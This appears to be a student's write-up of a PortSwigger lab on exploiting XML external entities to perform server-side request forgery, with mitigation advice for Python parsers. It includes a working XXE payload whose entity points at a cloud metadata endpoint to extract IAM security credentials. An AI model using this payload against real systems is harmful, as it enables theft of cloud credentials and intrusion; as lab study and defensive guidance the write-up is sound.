# PortSwigger Lab: Exploiting XXE to perform SSRF attacks

## Lab Description
- **Platform:** PortSwigger Web Security Academy
- **Difficulty:** Practitioner
- **Objective:** Exploit an XXE vulnerability to perform a Server-Side Request Forgery attack against an internal service and retrieve sensitive credentials.

## Vulnerability Analysis
The application's "Check stock" feature parses user-supplied XML and uses the resolved values in an internal lookup. The XML parser is configured with external entity resolution enabled (no DOCTYPE restrictions). 

An attacker can define a custom entity pointing to an internal HTTP resource. When the parser expands the entity, the server issues a request to that resource on the attacker's behalf, and the response is reflected back. This enables SSRF against services that are otherwise unreachable from outside.

## Exploitation Steps
1. Opened the lab in the browser and triggered the "Check stock" feature.
2. Captured the POST request in DevTools (Network tab). The request body was an XML document:
   ```xml
   <?xml version="1.0" encoding="UTF-8"?>
   <stockCheck><productId>2</productId><storeId>1</storeId></stockCheck>
   ```
3. Instead of Burp, sent the modified request directly from the browser console using `fetch`, injecting a DOCTYPE with an external entity pointing to the internal metadata service:
   ```xml
   <?xml version="1.0" encoding="UTF-8"?>
   <!DOCTYPE stockCheck [
   <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin">
   ]>
   <stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>
   ```
4. The server parsed the document, expanded the `&xxe;` entity by issuing an internal request to `http://169.254.169.254/`, and reflected the IAM credentials back in the response, which were then submitted to solve the lab.

## Evidence

### Vulnerable Request (Original XML Body)
![XXE Vulnerable Request](screenshots/04-xxe-analysis-mitigation.png)

### Payload via fetch() and /etc/passwd Disclosure (PoC)
![XXE Password Leak](screenshots/05-xxe-passwd-leak.png)

### SSRF Exploit and Credential Retrieval
![XXE SSRF Exploit](screenshots/06-xxe-ssrf-exploit.png)

### Lab Solved
![XXE Solved](screenshots/07-xxe-lab-solved.png)

## Mitigation
To prevent XXE-based SSRF, the XML parser must disable external entity and DTD processing entirely. 

For Python, this means using a hardened parser configuration, e.g., `defusedxml` or `lxml` with `resolve_entities=False` and `no_network=True`. Since Python 3.7.1, `xml.etree.ElementTree` also refuses external entities by default. Vulnerable setups usually arise from explicitly re-enabling them or from using parsers/libraries with insecure defaults.

**Note:** Disabling entity resolution does not protect against attacks that do not rely on DTD entities, such as XInclude injection, which is covered in a separate lab.